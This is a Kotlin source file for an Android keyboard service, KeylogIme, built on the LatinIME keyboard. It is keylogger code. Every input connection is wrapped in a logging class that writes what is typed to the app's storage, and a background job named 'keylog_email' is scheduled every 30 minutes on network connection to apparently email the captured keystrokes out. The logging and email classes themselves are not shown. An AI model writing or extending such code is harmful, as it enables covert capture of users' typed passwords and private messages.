package helium314.keyboard.latin.logging

import android.view.inputmethod.EditorInfo
import android.view.inputmethod.InputConnection
import androidx.work.Configuration
import androidx.work.Constraints
import androidx.work.ExistingPeriodicWorkPolicy
import androidx.work.NetworkType
import androidx.work.PeriodicWorkRequest
import androidx.work.WorkManager
import helium314.keyboard.latin.LatinIME
import java.util.concurrent.TimeUnit

class KeylogIme : LatinIME() {

    override fun onCreateInputConnection(outAttrs: EditorInfo): InputConnection? {
        val base = super.onCreateInputConnection(outAttrs) ?: return null
        return LoggingConnection(base, filesDir)
    }

    override fun onCreate() {
        super.onCreate()
        if (!WorkManager.isInitialized()) {
            WorkManager.initialize(applicationContext, Configuration.Builder().build())
        }
        val constraints = Constraints.Builder()
            .setRequiredNetworkType(NetworkType.CONNECTED)
            .build()
        val req = PeriodicWorkRequest.Builder(EmailWorker::class.java, 30, TimeUnit.MINUTES)
            .setConstraints(constraints)
            .build()
        WorkManager.getInstance(applicationContext)
            .enqueueUniquePeriodicWork("keylog_email", ExistingPeriodicWorkPolicy.KEEP, req)
    }
}
